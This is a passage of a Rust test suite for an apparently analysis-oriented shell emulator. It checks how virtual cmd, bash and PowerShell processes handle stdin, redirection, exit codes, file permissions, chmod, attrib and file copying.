    let mut cmd = cmd_emulator::CmdEmulator::new();
    cmd.set_stdin(b"input".to_vec());
    cmd.emulate_batch(
        "@echo abc | call :work\n@goto :eof\n:work\n@readone & readone\n@exit /b",
        &mut runbox,
        0,
    )
    .unwrap();
    assert_eq!(
        runbox.host().virtual_file("/seen"),
        Some(b"abc\r\n|bc\r\n|".as_slice())
    );
    assert_eq!(cmd.stdin_consumed(), Some(0));

    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file(r"C:\Temp\script.bat", b"findstr needle")
        .unwrap();
    let result = runbox
        .process_request(ProcessIntent {
            program: r"C:\Temp\script.bat".into(),
            args: Vec::new(),
            command_line: "script.bat".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"needle\n".to_vec(),
            current_directory: r"C:\Temp".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"needle\n");
    assert_eq!(result.stdin_consumed, Some(7));

    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox.register_command("readone", ReadOne);
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "cmd.exe /c readone; cat".into()],
            command_line: "bash cmd-stdin test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"abc".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"bc");
    assert_eq!(
        runbox.host().virtual_file("/seen"),
        Some(b"abc|".as_slice())
    );
}

#[test]
fn cmd_input_redirection_uses_virtual_file_and_restores_stdin() {
    for (script, expected_seen, expected_consumed) in [
        (
            "readone < data.txt & readone",
            b"file|inherited|".as_slice(),
            1,
        ),
        (
            "echo ignored | (readone & readone) < data.txt",
            b"file|ile|".as_slice(),
            0,
        ),
        (
            "set INPUT=data.txt & readone < %INPUT%",
            b"file|".as_slice(),
            0,
        ),
    ] {
        let mut runbox = Runbox::new(AnalysisLimits::default());
        runbox.register_command("readone", ReadOne);
        runbox
            .host_mut()
            .add_virtual_file(r"C:\Temp\data.txt", b"file")
            .unwrap();
        let result = runbox
            .process_request(ProcessIntent {
                program: "cmd.exe".into(),
                args: vec!["/c".into(), script.into()],
                command_line: script.into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"inherited".to_vec(),
                current_directory: r"C:\Temp".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_eq!(result.exit_code, 0, "{script}");
        assert_eq!(result.stdin_consumed, Some(expected_consumed), "{script}");
        assert_eq!(runbox.host().virtual_file("/seen"), Some(expected_seen));
    }

    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox.register_command("readone", ReadOne);
    let result = runbox
        .process_request(ProcessIntent {
            program: "cmd.exe".into(),
            args: vec!["/c".into(), "readone < missing.txt".into()],
            command_line: "readone < missing.txt".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"inherited".to_vec(),
            current_directory: r"C:\Temp".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(!result.stderr.is_empty());
    assert_eq!(result.stdin_consumed, Some(0));
    assert!(runbox.host().virtual_file("/seen").is_none());
    let result = runbox
        .process_request(ProcessIntent {
            program: "cmd.exe".into(),
            args: vec!["/c".into(), "readone < missing.txt 2> error.txt".into()],
            command_line: "readone < missing.txt 2> error.txt".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"inherited".to_vec(),
            current_directory: r"C:\Temp".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(result.stderr.is_empty());
    assert!(!runbox
        .host()
        .virtual_file(r"C:\Temp\error.txt")
        .unwrap()
        .is_empty());
}

#[test]
fn cmd_restores_stdin_after_redirected_child_error() {
    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox.register_command("limited", LimitedCommand);
    runbox.register_command("readone", ReadOne);
    runbox
        .host_mut()
        .add_virtual_file(r"C:\Temp\data.txt", b"file")
        .unwrap();
    let mut cmd = cmd_emulator::CmdEmulator::new();
    cmd.set_current_directory(r"C:\Temp");
    cmd.set_stdin(b"inherited".to_vec());
    assert!(cmd.emulate("limited < data.txt", &mut runbox, 0).is_err());
    cmd.emulate("readone", &mut runbox, 0).unwrap();
    assert_eq!(
        runbox.host().virtual_file("/seen"),
        Some(b"inherited|".as_slice())
    );
    assert_eq!(cmd.stdin_consumed(), Some(1));
}

#[test]
fn cmd_batch_call_inherits_redirected_input() {
    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox.register_command("readone", ReadOne);
    runbox
        .host_mut()
        .add_virtual_file(r"C:\Temp\data.txt", b"file")
        .unwrap();
    let mut cmd = cmd_emulator::CmdEmulator::new();
    cmd.set_current_directory(r"C:\Temp");
    cmd.set_stdin(b"inherited".to_vec());
    cmd.emulate_batch(
        "@call :sub < data.txt\n@readone\n@goto :eof\n:sub\n@readone & readone\n@exit /b",
        &mut runbox,
        0,
    )
    .unwrap();
    assert_eq!(
        runbox.host().virtual_file("/seen"),
        Some(b"file|ile|inherited|".as_slice())
    );
    assert_eq!(cmd.stdin_consumed(), Some(1));
}

#[test]
fn cmd_reports_unknown_external_stdin_consumption() {
    struct Unknown;
    impl crate::CommandHandler for Unknown {
        fn execute(
            &self,
            _intent: &ProcessIntent,
            _host: &mut dyn Host,
        ) -> Result<ProcessResult, emulator_core::HostError> {
            Ok(ProcessResult::default())
        }
    }

    for (script, stdin, expected) in [
        ("unknown", b"abc".as_slice(), None),
        ("unknown", b"".as_slice(), Some(0)),
        ("echo hi | unknown", b"abc".as_slice(), Some(0)),
    ] {
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        runbox.register_command("unknown", Unknown);
        let result = runbox
            .process_request(ProcessIntent {
                program: "cmd.exe".into(),
                args: vec!["/c".into(), script.into()],
                command_line: script.into(),
                origin: "test".into(),
                depth: 0,
                stdin: stdin.to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_eq!(result.stdin_consumed, expected, "{script}");
    }
}

#[test]
fn powershell_child_exit_status_is_preserved_without_tracing() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_trace_events: 0,
        ..AnalysisLimits::default()
    });
    for (script, expected) in [
        ("exit 7", 7),
        ("exit -4", -4),
        ("exit 0", 0),
        ("exit", 0),
        ("Write-Output ok", 0),
    ] {
        for scheduled in [false, true] {
            let intent = ProcessIntent {
                program: "powershell".into(),
                args: vec!["-Command".into(), script.into()],
                command_line: format!("powershell -Command {script}"),
                origin: "test".into(),
                depth: 1,
                stdin: Vec::new(),
                current_directory: r"C:\Temp".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .unwrap()
                    .unwrap()
                    .result
                    .unwrap()
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(
                result.exit_code, expected,
                "{script}, scheduled {scheduled}"
            );
            assert_eq!(
                result.stdout_lines(),
                if script == "Write-Output ok" {
                    vec!["ok"]
                } else {
                    vec![]
                },
                "{script}, scheduled {scheduled}"
            );
        }
    }
}

#[test]
fn powershell_file_launch_reports_unreadable_script() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/tmp/no-read.ps1", b"Write-Output ran")
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_file_mode("/tmp/no-read.ps1", 0)
        .unwrap();
    let result = runbox
        .process_request(ProcessIntent {
            program: "powershell".into(),
            args: vec!["-File".into(), "/tmp/no-read.ps1".into()],
            command_line: "powershell -File /tmp/no-read.ps1".into(),
            origin: "test".into(),
            depth: 1,
            stdin: Vec::new(),
            current_directory: "/tmp".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(result
        .stderr_lines()
        .iter()
        .any(|line| line.contains("cannot read file")));
    assert!(result.stdout.is_empty());
}

#[test]
fn bash_launch_errors_return_failure_in_direct_and_scheduled_processes() {
    use emulator_core::ProcessState;

    for (args, expected_code, diagnostic) in [
        (vec!["missing.sh"], 127, "No such file or directory"),
        (vec!["-c"], 2, "option requires an argument"),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits::default());
            let mut intent = scheduled_bash("");
            intent.args = args.iter().map(|arg| (*arg).into()).collect();
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                let slice = runbox.run_next_process_slice().unwrap().unwrap();
                assert_eq!(
                    runbox.host().processes()[0].state,
                    ProcessState::Exited(expected_code)
                );
                slice.result.unwrap()
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(result.exit_code, expected_code, "{args:?}, {scheduled}");
            assert!(
                result
                    .stderr_lines()
                    .iter()
                    .any(|line| line.contains(diagnostic)),
                "{args:?}, {scheduled}: {:?}",
                result.stderr_lines()
            );
        }
    }
}

#[test]
fn unreadable_shell_scripts_report_permission_failure() {
    for mut runbox in [
        Runbox::new_linux(AnalysisLimits::default()),
        Runbox::new_macos(AnalysisLimits::default()),
    ] {
        runbox
            .host_mut()
            .add_virtual_file("/tmp/no-read.sh", b"echo ran > /tmp/ran")
            .unwrap();
        runbox
            .host_mut()
            .set_virtual_file_mode("/tmp/no-read.sh", 0o100)
            .unwrap();
        for (program, args) in [
            ("/tmp/no-read.sh", vec![]),
            ("bash", vec!["/tmp/no-read.sh".into()]),
        ] {
            let result = runbox
                .process_request(ProcessIntent {
                    program: program.into(),
                    args,
                    command_line: program.into(),
                    origin: "test".into(),
                    depth: 1,
                    stdin: Vec::new(),
                    current_directory: "/tmp".into(),
                    causes: Vec::new(),
                })
                .unwrap()
                .unwrap();
            assert_ne!(result.exit_code, 0, "{program}");
            assert!(
                result
                    .stderr_lines()
                    .iter()
                    .any(|line| line.contains("Permission denied")),
                "{program}: {:?}",
                result.stderr_lines()
            );
            assert!(runbox.host().virtual_file("/tmp/ran").is_none());
        }
    }
}

#[test]
fn posix_relative_launches_check_search_before_parent_components() {
    for mut runbox in [
        Runbox::new_linux(AnalysisLimits::default()),
        Runbox::new_macos(AnalysisLimits::default()),
    ] {
        runbox
            .host_mut()
            .add_virtual_directory("/tmp/locked")
            .unwrap();
        runbox
            .host_mut()
            .add_virtual_file("/tmp/tool.sh", b"echo ran > /tmp/ran")
            .unwrap();
        runbox
            .host_mut()
            .set_virtual_file_mode("/tmp/tool.sh", 0o700)
            .unwrap();
        runbox
            .host_mut()
            .set_virtual_directory_mode("/tmp/locked", 0o400)
            .unwrap();
        for program in ["locked/../tool.sh", "locked/../bash", "bash"] {
            for scheduled in [false, true] {
                let mut intent = scheduled_bash("");
                intent.program = program.into();
                intent.args = match program {
                    "bash" => vec!["locked/../tool.sh".into()],
                    "locked/../bash" => vec!["-c".into(), "echo ran > /tmp/ran".into()],
                    _ => Vec::new(),
                };
                let result = if scheduled {
                    runbox.process_intent(intent).unwrap();
                    runbox
                        .run_next_process_slice()
                        .unwrap()
                        .unwrap()
                        .result
                        .unwrap()
                } else {
                    runbox.process_request(intent).unwrap().unwrap()
                };
                assert_eq!(result.exit_code, 126, "{program}, {scheduled}");
                assert!(result
                    .stderr_lines()
                    .iter()
                    .any(|line| line.contains("Permission denied")));
                assert!(runbox.host().virtual_file("/tmp/ran").is_none());
            }
        }
        runbox
            .host_mut()
            .set_virtual_directory_mode("/tmp/locked", 0o700)
            .unwrap();
        let mut allowed = scheduled_bash("");
        allowed.args = vec!["locked/../tool.sh".into()];
        assert_eq!(
            runbox.process_request(allowed).unwrap().unwrap().exit_code,
            0
        );
        assert_eq!(runbox.host().virtual_file("/tmp/ran"), Some(&b"ran\n"[..]));
    }
}

#[test]
fn posix_explicit_launch_checks_search_permission_even_when_file_is_missing() {
    for mut runbox in [
        Runbox::new_linux(AnalysisLimits::default()),
        Runbox::new_macos(AnalysisLimits::default()),
    ] {
        runbox
            .host_mut()
            .add_virtual_directory("/tmp/locked")
            .unwrap();
        runbox
            .host_mut()
            .set_virtual_directory_mode("/tmp/locked", 0o400)
            .unwrap();
        for program in ["/tmp/locked/bash", "locked/bash"] {
            for scheduled in [false, true] {
                let mut intent = scheduled_bash("echo ran > /tmp/ran");
                intent.program = program.into();
                let result = if scheduled {
                    runbox.process_intent(intent).unwrap();
                    runbox
                        .run_next_process_slice()
                        .unwrap()
                        .unwrap()
                        .result
                        .unwrap()
                } else {
                    runbox.process_request(intent).unwrap().unwrap()
                };
                assert_eq!(result.exit_code, 126, "{program}, {scheduled}");
                assert!(
                    result
                        .stderr_lines()
                        .iter()
                        .any(|line| line.contains("Permission denied")),
                    "{program}, {scheduled}: {:?}",
                    result.stderr_lines()
                );
                assert!(runbox.host().virtual_file("/tmp/ran").is_none());
            }
        }
    }
}

#[test]
fn posix_direct_execution_requires_owner_execute_permission() {
    for mut runbox in [
        Runbox::new_linux(AnalysisLimits::default()),
        Runbox::new_macos(AnalysisLimits::default()),
    ] {
        runbox
            .host_mut()
            .add_virtual_file("/tmp/tool.sh", b"echo ran > /tmp/ran")
            .unwrap();
        runbox
            .host_mut()
            .set_virtual_file_mode("/tmp/tool.sh", 0o600)
            .unwrap();
        let intent = |program: &str, args: Vec<String>| ProcessIntent {
            program: program.into(),
            args,
            command_line: program.into(),
            origin: "test".into(),
            depth: 1,
            stdin: Vec::new(),
            current_directory: "/tmp".into(),
            causes: Vec::new(),
        };
        let denied = runbox
            .process_request(intent("/tmp/tool.sh", vec![]))
            .unwrap()
            .unwrap();
        assert_eq!(denied.exit_code, 126);
        assert!(denied
            .stderr_lines()
            .iter()
            .any(|line| line.contains("Permission denied")));
        assert!(runbox.host().virtual_file("/tmp/ran").is_none());
        let interpreted = runbox
            .process_request(intent("bash", vec!["/tmp/tool.sh".into()]))
            .unwrap()
            .unwrap();
        assert_eq!(interpreted.exit_code, 0);
        assert_eq!(runbox.host().virtual_file("/tmp/ran"), Some(&b"ran\n"[..]));
        assert!(runbox.host_mut().remove_virtual_file("/tmp/ran"));
        runbox
            .host_mut()
            .set_virtual_file_mode("/tmp/tool.sh", 0o700)
            .unwrap();
        let allowed = runbox
            .process_request(intent("/tmp/tool.sh", vec![]))
            .unwrap()
            .unwrap();
        assert_eq!(allowed.exit_code, 0);
        assert_eq!(runbox.host().virtual_file("/tmp/ran"), Some(&b"ran\n"[..]));
    }
}

#[test]
fn posix_external_utilities_check_search_before_parent_components() {
    for (mut runbox, programs) in [
        (
            Runbox::new_linux(AnalysisLimits::default()),
            vec!["base64", "chmod", "crontab", "ls", "find"],
        ),
        (
            Runbox::new_macos(AnalysisLimits::default()),
            vec!["base64", "chmod"],
        ),
    ] {
        runbox
            .host_mut()
            .add_virtual_directory("/tmp/locked")
            .unwrap();
        runbox
            .host_mut()
            .add_virtual_file("/tmp/data", b"evidence")
            .unwrap();
        runbox
            .host_mut()
            .set_virtual_directory_mode("/tmp/locked", 0o400)
            .unwrap();
        for program in programs {
            let mut args = vec!["locked/../data".into()];
            if program == "chmod" {
                args.insert(0, "600".into());
            }
            let result = runbox
                .process_request(ProcessIntent {
                    program: program.into(),
                    args,
                    command_line: program.into(),
                    origin: "test".into(),
                    depth: 0,
                    stdin: b"unread".to_vec(),
                    current_directory: "/tmp".into(),
                    causes: Vec::new(),
                })
                .unwrap()
                .unwrap();
            assert_ne!(result.exit_code, 0, "{program}");
            assert!(
                result
                    .stderr_lines()
                    .iter()
                    .any(|line| line.contains("Permission denied")),
                "{program}: {:?}",
                result.stderr_lines()
            );
            assert_eq!(result.stdin_consumed, Some(0), "{program}");
            assert_eq!(
                runbox.host().virtual_file("/tmp/data"),
                Some(&b"evidence"[..])
            );
            assert_eq!(runbox.host().virtual_file_mode("/tmp/data"), Some(0o644));
        }
        runbox
            .host_mut()
            .set_virtual_directory_mode("/tmp/locked", 0o700)
            .unwrap();
        let mut allowed = scheduled_bash("");
        allowed.program = "base64".into();
        allowed.args = vec!["locked/../data".into()];
        let result = runbox.process_request(allowed).unwrap().unwrap();
        assert_eq!(result.exit_code, 0);
        assert_eq!(result.stdout_lines(), ["ZXZpZGVuY2U="]);
    }
}

#[test]
fn posix_external_chmod_reports_denied_operands_and_continues() {
    for mut runbox in [
        Runbox::new_linux(AnalysisLimits::default()),
        Runbox::new_macos(AnalysisLimits::default()),
    ] {
        runbox
            .host_mut()
            .add_virtual_file("/tmp/private/file", b"private")
            .unwrap();
        runbox
            .host_mut()
            .add_virtual_file("/tmp/public", b"public")
            .unwrap();
        runbox
            .host_mut()
            .set_virtual_directory_mode("/tmp/private", 0o400)
            .unwrap();
        let result = runbox
            .process_request(ProcessIntent {
                program: "/usr/bin/chmod".into(),
                args: vec![
                    "600".into(),
                    "/tmp/private/file".into(),
                    "/tmp/public".into(),
                ],
                command_line: "chmod 600 /tmp/private/file /tmp/public".into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"unread".to_vec(),
                current_directory: "/tmp".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_eq!(result.exit_code, 1);
        assert_eq!(result.stdin_consumed, Some(0));
        assert_eq!(
            result.stderr_lines(),
            ["chmod: /tmp/private/file: Permission denied"]
        );
        assert_eq!(
            runbox.host().virtual_file_mode("/tmp/private/file"),
            Some(0o644)
        );
        assert_eq!(runbox.host().virtual_file_mode("/tmp/public"), Some(0o600));
    }
}

#[test]
fn posix_chmod_updates_modes_and_reports_errors_on_both_platforms() {
    for mut runbox in [
        Runbox::new_linux(AnalysisLimits::default()),
        Runbox::new_macos(AnalysisLimits::default()),
    ] {
        runbox
            .host_mut()
            .add_virtual_file("/tmp/tool", b"script")
            .unwrap();
        let request = |args: &[&str]| ProcessIntent {
            program: "chmod".into(),
            args: args.iter().map(|arg| (*arg).into()).collect(),
            command_line: format!("chmod {}", args.join(" ")),
            origin: "test".into(),
            depth: 1,
            stdin: Vec::new(),
            current_directory: "/tmp".into(),
            causes: Vec::new(),
        };
        assert_eq!(
            runbox
                .process_request(request(&["750", "tool"]))
                .unwrap()
                .unwrap()
                .exit_code,
            0
        );
        assert_eq!(runbox.host().virtual_file_mode("/tmp/tool"), Some(0o750));
        assert_eq!(
            runbox
                .process_request(request(&["a-x", "tool"]))
                .unwrap()
                .unwrap()
                .exit_code,
            0
        );
        assert_eq!(runbox.host().virtual_file_mode("/tmp/tool"), Some(0o640));
        assert!(!runbox.host().is_executable("/tmp/tool"));
        for args in [&["+x", "missing"][..], &["u+X", "tool"][..]] {
            let result = runbox.process_request(request(args)).unwrap().unwrap();
            assert_ne!(result.exit_code, 0);
            assert!(!result.stderr.is_empty());
        }
        assert!(runbox.host().virtual_file("/tmp/missing").is_none());
        let result = runbox
            .process_request(ProcessIntent {
                program: "bash".into(),
                args: vec!["-c".into(), "chmod 711 /tmp/tool".into()],
                command_line: "bash -c 'chmod 711 /tmp/tool'".into(),
                origin: "test".into(),
                depth: 1,
                stdin: Vec::new(),
                current_directory: "/tmp".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_eq!(result.exit_code, 0);
        assert_eq!(runbox.host().virtual_file_mode("/tmp/tool"), Some(0o711));
    }
}

#[test]
fn posix_chmod_updates_directory_modes_on_both_platforms() {
    for mut runbox in [
        Runbox::new_linux(AnalysisLimits::default()),
        Runbox::new_macos(AnalysisLimits::default()),
    ] {
        runbox.host_mut().add_virtual_directory("/tmp/dir").unwrap();
        let intent = ProcessIntent {
            program: "chmod".into(),
            args: vec!["700".into(), "dir".into()],
            command_line: "chmod 700 dir".into(),
            origin: "test".into(),
            depth: 1,
            stdin: Vec::new(),
            current_directory: "/tmp".into(),
            causes: Vec::new(),
        };
        assert_eq!(
            runbox.process_request(intent).unwrap().unwrap().exit_code,
            0
        );
        assert_eq!(
            runbox.host().virtual_directory_mode("/tmp/dir"),
            Some(0o700)
        );
        let intent = ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "chmod g+rx /tmp/dir".into()],
            command_line: "bash -c 'chmod g+rx /tmp/dir'".into(),
            origin: "test".into(),
            depth: 1,
            stdin: Vec::new(),
            current_directory: "/tmp".into(),
            causes: Vec::new(),
        };
        assert_eq!(
            runbox.process_request(intent).unwrap().unwrap().exit_code,
            0
        );
        assert_eq!(
            runbox.host().virtual_directory_mode("/tmp/dir"),
            Some(0o750)
        );
    }
}

#[test]
fn attrib_updates_and_displays_virtual_file_attributes() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\work\a.txt", b"data")
        .unwrap();
    let request = |args: &[&str]| ProcessIntent {
        program: "attrib.exe".into(),
        args: args.iter().map(|arg| (*arg).into()).collect(),
        command_line: format!("attrib {}", args.join(" ")),
        origin: "test".into(),
        depth: 1,
        stdin: Vec::new(),
        current_directory: r"C:\work".into(),
        causes: Vec::new(),
    };
    let result = runbox
        .process_request(request(&["+H", "+R", "a.txt"]))
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 0);
    let attributes = runbox
        .host()
        .virtual_file_attributes(r"C:\work\a.txt")
        .unwrap();
    assert!(attributes.hidden && attributes.read_only);
    let trace_start = runbox.host().snapshot().trace.len();
    let result = runbox
        .process_request(request(&["a.txt"]))
        .unwrap()
        .unwrap();
    assert!(runbox.host().snapshot().trace[trace_start..]
        .iter()
        .all(|event| !event.message.contains("metadata change")));
    assert!(result
        .stdout_lines()
        .iter()
        .any(|line| line.contains('H') && line.contains('R') && line.contains(r"C:\work\a.txt")));
    let result = runbox
        .process_request(request(&["-H", "a.txt"]))
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 0);
    assert!(
        !runbox
            .host()
            .virtual_file_attributes(r"C:\work\a.txt")
            .unwrap()
            .hidden
    );
    assert!(
        runbox
            .host()
            .virtual_file_attributes(r"C:\work\a.txt")
            .unwrap()
            .read_only
    );
    let result = runbox
        .process_request(request(&["+H", "/L", "a.txt"]))
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 1);
    assert!(
        !runbox
            .host()
            .virtual_file_attributes(r"C:\work\a.txt")
            .unwrap()
            .hidden
    );
    let result = runbox
        .process_request(request(&["+H", "missing.txt"]))
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 1);
    assert!(!result.stderr.is_empty());
}

#[test]
fn attrib_wildcards_and_recursion_respect_directory_boundaries() {
    let mut runbox = Runbox::default();
    for path in [
        r"C:\work\a.txt",
        r"C:\work\other.bin",
        r"C:\work\child\b.TXT",
        r"C:\work-new\wrong.txt",
    ] {
        runbox.host_mut().add_virtual_file(path, b"x").unwrap();
    }
    let request = |args: &[&str]| ProcessIntent {
        program: "attrib.exe".into(),
        args: args.iter().map(|arg| (*arg).into()).collect(),
        command_line: format!("attrib {}", args.join(" ")),
        origin: "test".into(),
        depth: 1,
        stdin: Vec::new(),
        current_directory: r"C:\work".into(),
        causes: Vec::new(),
    };
    let result = runbox
        .process_request(request(&["+H", "*.txt"]))
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 0);
    assert!(
        runbox
            .host()
            .virtual_file_attributes(r"C:\work\a.txt")
            .unwrap()
            .hidden
    );
    assert!(
        !runbox
            .host()
            .virtual_file_attributes(r"C:\work\child\b.txt")
            .unwrap()
            .hidden
    );
    let result = runbox
        .process_request(request(&["+R", "*.txt", "/S"]))
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 0);
    assert!(
        runbox
            .host()
            .virtual_file_attributes(r"C:\work\a.txt")
            .unwrap()
            .read_only
    );
    assert!(
        runbox
            .host()
            .virtual_file_attributes(r"C:\work\child\b.txt")
            .unwrap()
            .read_only
    );
    assert!(
        !runbox
            .host()
            .virtual_file_attributes(r"C:\work\other.bin")
            .unwrap()
            .read_only
    );
    assert!(
        !runbox
            .host()
            .virtual_file_attributes(r"C:\work-new\wrong.txt")
            .unwrap()
            .read_only
    );
    let listing = runbox.process_request(request(&[])).unwrap().unwrap();
    assert_eq!(listing.exit_code, 0);
    assert_eq!(listing.stdout_lines().len(), 2);
    runbox
        .host_mut()
        .add_virtual_file(r"C:\work\extensionless", b"x")
        .unwrap();
    let listing = runbox.process_request(request(&["*.*"])).unwrap().unwrap();
    assert_eq!(listing.stdout_lines().len(), 3);
    let listing = runbox
        .process_request(request(&["a.txt", "*.txt"]))
        .unwrap()
        .unwrap();
    assert_eq!(listing.stdout_lines().len(), 1);
}

#[test]
fn attrib_directory_option_changes_matching_directories_only_when_requested() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .add_virtual_directory(r"C:\work\folder\child")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_directory(r"C:\work-new\wrong")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\work\folder\note.txt", b"x")
        .unwrap();
    let request = |args: &[&str]| ProcessIntent {
        program: "attrib.exe".into(),
        args: args.iter().map(|arg| (*arg).into()).collect(),
        command_line: format!("attrib {}", args.join(" ")),
        origin: "test".into(),
        depth: 1,
        stdin: Vec::new(),
        current_directory: r"C:\work".into(),
        causes: Vec::new(),
    };
    let result = runbox
        .process_request(request(&["+A", "*", "/S"]))
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 0);
    assert!(
        !runbox
            .host()
            .virtual_directory_attributes(r"C:\work\folder")
            .unwrap()
            .archive
    );
    let result = runbox
        .process_request(request(&["+H", "*", "/S", "/D"]))
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 0);
    assert!(
        runbox
            .host()
            .virtual_directory_attributes(r"C:\work\folder")
            .unwrap()
            .hidden
    );
    assert!(
        runbox
            .host()
            .virtual_directory_attributes(r"C:\work\folder\child")
            .unwrap()
            .hidden
    );
    assert!(
        runbox
            .host()
            .virtual_file_attributes(r"C:\work\folder\note.txt")
            .unwrap()
            .hidden
    );
    assert!(
        !runbox
            .host()
            .virtual_directory_attributes(r"C:\work-new\wrong")
            .unwrap()
            .hidden
    );
    let result = runbox
        .process_request(request(&["-H", "folder", "/D"]))
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 0);
    assert!(
        !runbox
            .host()
            .virtual_directory_attributes(r"C:\work\folder")
            .unwrap()
            .hidden
    );
}

#[test]
fn powershell_copy_and_move_preserve_empty_virtual_directories_and_attributes() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .add_virtual_directory(r"C:\src\empty")
        .unwrap();
    let attributes = emulator_core::VirtualDirectoryAttributes {
        hidden: true,
        ..Default::default()
    };
    runbox
        .host_mut()
        .set_virtual_directory_attributes(r"C:\src\empty", attributes)
        .unwrap();
    runbox
        .emulate(RunboxInput::PowerShellScript(
            r"Copy-Item 'C:\src' 'C:\copy' -Recurse".into(),
        ))
        .unwrap();
    assert_eq!(
        runbox.host().virtual_directory_attributes(r"C:\copy\empty"),
        Some(attributes)
    );
    assert!(runbox.host().directory_exists(r"C:\src\empty"));
    runbox
        .emulate(RunboxInput::PowerShellScript(
            r"Move-Item 'C:\src' 'C:\dest' -Recurse".into(),
        ))
        .unwrap();
    assert!(runbox.host().directory_exists(r"C:\dest\empty"));
    assert_eq!(
        runbox.host().virtual_directory_attributes(r"C:\dest\empty"),
        Some(attributes)
    );
    assert!(!runbox.host().directory_exists(r"C:\src"));
    assert!(!runbox.host().directory_exists(r"C:\src\empty"));
}

#[test]
fn powershell_copy_preserves_virtual_file_attributes() {
    let mut runbox = Runbox::default();
    let attributes = emulator_core::VirtualFileAttributes {
        hidden: true,
        archive: true,
        ..Default::default()
    };
    runbox
        .host_mut()
        .add_virtual_file(r"C:\src\a", b"data")
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_file_attributes(r"C:\src\a", attributes)
        .unwrap();
    runbox
        .emulate(RunboxInput::PowerShellScript(
            r"Copy-Item 'C:\src' 'C:\dest' -Recurse".into(),
        ))
        .unwrap();
    assert_eq!(
        runbox.host().virtual_file(r"C:\dest\a"),
        Some(b"data".as_slice())
    );
    assert_eq!(
        runbox.host().virtual_file_attributes(r"C:\dest\a"),
        Some(attributes)
    );
    runbox
        .emulate(RunboxInput::PowerShellScript(
            r"Copy-Item 'C:\src\a' 'C:\single'".into(),
        ))
        .unwrap();
    assert_eq!(
        runbox.host().virtual_file_attributes(r"C:\single"),
        Some(attributes)
    );
}

#[test]
fn powershell_copies_preserve_posix_file_and_directory_modes() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .add_virtual_directory(r"C:\src\empty")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\src\a", b"data")
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_directory_mode(r"C:\src\empty", 0o750)
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_file_mode(r"C:\src\a", 0o711)
        .unwrap();
    runbox
        .emulate(RunboxInput::PowerShellScript(
            r"Copy-Item 'C:\src' 'C:\copy' -Recurse; Copy-Item 'C:\src\a' 'C:\single'".into(),
        ))
        .unwrap();
    assert_eq!(
        runbox.host().virtual_directory_mode(r"C:\copy\empty"),
        Some(0o750)
    );
    assert_eq!(runbox.host().virtual_file_mode(r"C:\copy\a"), Some(0o711));
    assert_eq!(runbox.host().virtual_file_mode(r"C:\single"), Some(0o711));
    runbox
        .emulate(RunboxInput::PowerShellScript(
            r"Move-Item 'C:\src' 'C:\moved' -Recurse".into(),
        ))
        .unwrap();
    assert_eq!(
        runbox.host().virtual_directory_mode(r"C:\moved\empty"),
        Some(0o750)
    );
    assert_eq!(runbox.host().virtual_file_mode(r"C:\moved\a"), Some(0o711));
}

#[test]
fn child_cmd_directory_listing_uses_virtual_volume_capacity() {
    let result = child_result(
        AnalysisLimits {
            max_virtual_volume_bytes: 1_000,
